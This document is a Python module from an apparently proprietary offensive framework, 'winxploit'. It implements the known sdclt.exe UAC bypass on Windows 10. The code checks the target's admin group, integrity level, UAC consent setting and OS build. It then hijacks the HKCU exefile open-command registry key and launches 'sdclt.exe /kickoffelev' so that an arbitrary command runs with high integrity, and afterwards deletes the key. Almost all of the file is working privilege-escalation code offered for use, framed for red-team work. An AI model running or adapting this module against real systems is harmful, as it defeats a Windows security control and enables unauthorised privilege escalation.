"""
winxploit.modules.escalation.uac.sdclt - Sdclt UAC Bypass
===========================================================

Bypasses UAC by abusing the ``sdclt.exe`` auto-elevated binary.

``sdclt.exe`` (Backup and Restore) is a Microsoft-signed binary that
auto-elevates when launched with the ``/kickoffelev`` flag.  It opens
``.exe`` files via the ``exefile`` protocol handler, querying
``HKCU\\Software\\Classes\\exefile\\Shell\\Open\\command``.

By hijacking this HKCU key, the attacker's payload is executed with
**high integrity** when ``sdclt.exe /kickoffelev`` is launched.

Attack flow:
    1. Create ``HKCU\\Software\\Classes\\exefile\\Shell\\Open\\command``
       with the payload as the ``(Default)`` value.
    2. Launch ``sdclt.exe /kickoffelev``.
    3. ``sdclt.exe`` reads the hijacked exefile handler and runs the
       payload with high integrity.
    4. Cleanup: delete the registry keys.

.. warning::

   This bypass does **not** work on Windows 11.  Microsoft patched the
   ``sdclt.exe`` handler lookup in Windows 11.

Prerequisites:
    - User must be in the local Administrators group.
    - Current integrity level must be Medium.
    - UAC not set to Always Notify.

Compatible OS: Windows 10 (not Windows 11)

MITRE ATT&CK: T1548.002 (Abuse Elevation Control Mechanism:
               Bypass User Account Control)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_REG_KEY = r"HKCU\Software\Classes\exefile\Shell\Open\command"

# Multi-locale integrity level patterns for whoami /groups output
_HIGH_INTEGRITY = (
    "high mandatory level",
    "hohe verbindlichkeitsstufe",
    "niveau obligatoire élevé",
    "nivel obligatorio alto",
)
_MEDIUM_INTEGRITY = (
    "medium mandatory level",
    "mittlere verbindlichkeitsstufe",
    "niveau obligatoire moyen",
    "nivel obligatorio medio",
)
_SYSTEM_INTEGRITY = (
    "system mandatory level",
    "systemverbindlichkeitsstufe",
    "niveau obligatoire système",
    "nivel obligatorio del sistema",
)


class SdcltBypass(BaseModule):
    """Bypass UAC using ``sdclt.exe /kickoffelev`` exefile protocol
    handler hijack to execute a command with high integrity.

    .. note:: This bypass is specific to **Windows 10** and does not
       work on Windows 11.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/uac/sdclt"
    description = (
        "UAC bypass via sdclt.exe exefile protocol handler hijack "
        "(Windows 10 only)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1548/002/",
        "https://enigma0x3.net/2017/03/17/fileless-uac-bypass-using-sdclt-exe/",
    ]
    mitre_attack = ["T1548.002"]
    target_os = ["Windows 10"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry key creation under HKCU\\Software\\Classes\\exefile",
        "Process creation (sdclt.exe, payload)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    _registry_created: bool

    def __init__(self) -> None:
        self._registry_created = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute with high integrity",
            option_type=OptionType.STRING,
            required=True,
            default="cmd.exe /c whoami > C:\\Windows\\Temp\\uac_bypass.txt",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks including Windows 10 OS verification."""
        try:
            checks_passed, details = await self._preflight_checks(session)
            if not checks_passed:
                return CheckResult.not_vulnerable(details=details)

            return CheckResult.likely_vulnerable(
                confidence=0.90,
                details=details,
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the sdclt UAC bypass."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  UAC Bypass -- sdclt.exe")
        output_lines.append("=" * 70)
        output_lines.append("")

        command = sanitize_command_arg(self.get_option("COMMAND"))

        try:
            # Pre-flight
            output_lines.append("[*] Running pre-flight checks ...")
            passed, details = await self._preflight_checks(session)
            if not passed:
                return ModuleResult.failure(
                    error=f"Pre-flight check failed: {details}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] {details}")
            output_lines.append("")

            # Step 1: Create registry key
            output_lines.append("[*] Setting up exefile protocol handler hijack ...")
            output_lines.append(f"[*] Registry key: {_REG_KEY}")
            output_lines.append(f"[*] Payload: {command}")

            _, stderr, rc = await self._exec(
                session,
                f'reg add "{_REG_KEY}" /ve /t REG_SZ /d "{command}" /f',
            )
            if rc != 0:
                return ModuleResult.failure(
                    error=f"Failed to set registry value: {stderr.strip()}",
                    output="\n".join(output_lines),
                )

            self._registry_created = True
            output_lines.append("[+] Registry key configured")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=_REG_KEY,
                    action=ArtifactAction.CREATED,
                    cleanup_command=r'reg delete "HKCU\Software\Classes\exefile" /f',
                    description="exefile protocol handler hijack for UAC bypass",
                )
            )
            output_lines.append("")

            # Step 2: Launch sdclt.exe /kickoffelev
            output_lines.append(
                "[*] Launching sdclt.exe /kickoffelev (auto-elevated) ..."
            )
            stdout, stderr, rc = await self._exec(
                session,
                "cmd.exe /c start /b sdclt.exe /kickoffelev",
            )

            await self._exec(session, "ping -n 3 127.0.0.1 >nul")

            output_lines.append("[+] sdclt.exe launched")
            output_lines.append("[+] Payload should execute with high integrity")
            output_lines.append("")

            # Step 3: Verify
            if "uac_bypass.txt" in command:
                stdout, _, rc = await self._exec(
                    session,
                    "type C:\\Windows\\Temp\\uac_bypass.txt 2>nul",
                )
                if rc == 0 and stdout.strip():
                    output_lines.append(
                        f"[+] Verification: command ran as {stdout.strip()}"
                    )
                else:
                    output_lines.append(
                        "[*] Verification file not found"
                    )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Sdclt bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  UAC BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "bypass_method": "sdclt",
                "registry_key": _REG_KEY,
                "command": command,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1548.002"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the exefile registry hijack."""
        if self._registry_created:
            _, _, rc = await self._exec(
                session,
                r'reg delete "HKCU\Software\Classes\exefile" /f',
            )
            return rc == 0
        return True

    # ======================================================================
    # Pre-flight checks
    # ======================================================================

    async def _preflight_checks(
        self, session: Any
    ) -> tuple[bool, str]:
        """Run pre-flight checks including Windows 10 verification."""
        # Check 1: Administrators group
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0 or not stdout:
            return False, "Unable to enumerate group membership"

        if "S-1-5-32-544" not in stdout:
            return False, "Current user is not in the local Administrators group"

        # Check 2: Integrity level
        lower = stdout.lower()
        if any(kw in lower for kw in _HIGH_INTEGRITY):
            return False, "Already running with High integrity"
        if any(kw in lower for kw in _SYSTEM_INTEGRITY):
            return False, "Already running as SYSTEM"

        integrity = "Medium" if any(kw in lower for kw in _MEDIUM_INTEGRITY) else "Unknown"

        # Check 3: UAC consent level
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
            'Policies\\System" /v ConsentPromptBehaviorAdmin',
        )
        consent_level = -1
        if rc == 0 and stdout:
            match = re.search(r"ConsentPromptBehaviorAdmin\s+REG_DWORD\s+0x(\w+)", stdout)
            if match:
                consent_level = int(match.group(1), 16)

        if consent_level == 2:
            return False, "ConsentPromptBehaviorAdmin=2 (Always Notify)"

        # Check 4: Windows 10 (not 11)
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName',
        )
        os_name = ""
        if rc == 0 and stdout:
            match = re.search(r"ProductName\s+REG_SZ\s+(.+)", stdout)
            if match:
                os_name = match.group(1).strip()

        if os_name and "11" in os_name:
            return False, (
                f"Windows 11 detected ({os_name}) -- "
                f"sdclt bypass is not supported on Windows 11"
            )

        # Check build number for Windows 11 detection (build >= 22000)
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" '
            '/v CurrentBuildNumber',
        )
        if rc == 0 and stdout:
            match = re.search(r"CurrentBuildNumber\s+REG_SZ\s+(\d+)", stdout)
            if match:
                build = int(match.group(1))
                if build >= 22000:
                    return False, (
                        f"Build {build} detected (Windows 11) -- "
                        f"sdclt bypass not supported"
                    )

        details = (
            f"Prerequisites met: Administrators member, "
            f"{integrity} integrity, consent_level={consent_level}"
        )
        if os_name:
            details += f", OS={os_name}"

        return True, details

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
